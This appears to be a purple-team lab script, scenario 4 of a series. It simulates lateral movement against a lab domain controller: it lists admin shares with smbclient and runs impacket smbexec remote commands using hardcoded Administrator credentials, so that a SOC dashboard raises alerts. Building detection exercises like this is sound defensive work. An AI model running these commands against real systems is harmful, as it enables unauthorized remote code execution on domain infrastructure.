#!/bin/bash
set -e

DC_IP="172.20.20.10"
DOMAIN="PURPLE.LAB"
USER="Administrator"
PASS="P@ssw0rd123!"

echo "========================================================================"
echo " [SCENARIO 4] Lateral Movement & Remote Execution via SMB"
echo " MITRE ATT&CK: T1021.002 (SMB/Admin Shares) & T1059 (Command Execution)"
echo "========================================================================"

echo "[*] Step 1: Listing administrative shares on Domain Controller ($DC_IP)..."
smbclient -L "//$DC_IP" -U "$DOMAIN/$USER%$PASS" -N || true

echo ""
echo "[*] Step 2: Executing remote command via smbexec (simulating stealth execution)..."
python3 -m impacket.examples.smbexec "$DOMAIN/$USER:$PASS@$DC_IP" << 'EOF'
whoami
hostname
ip addr show
exit
EOF

echo ""
echo "[+] Scenario 4 Complete. Check Blue SOC Dashboard (:8443) for SMB activity alerts!"
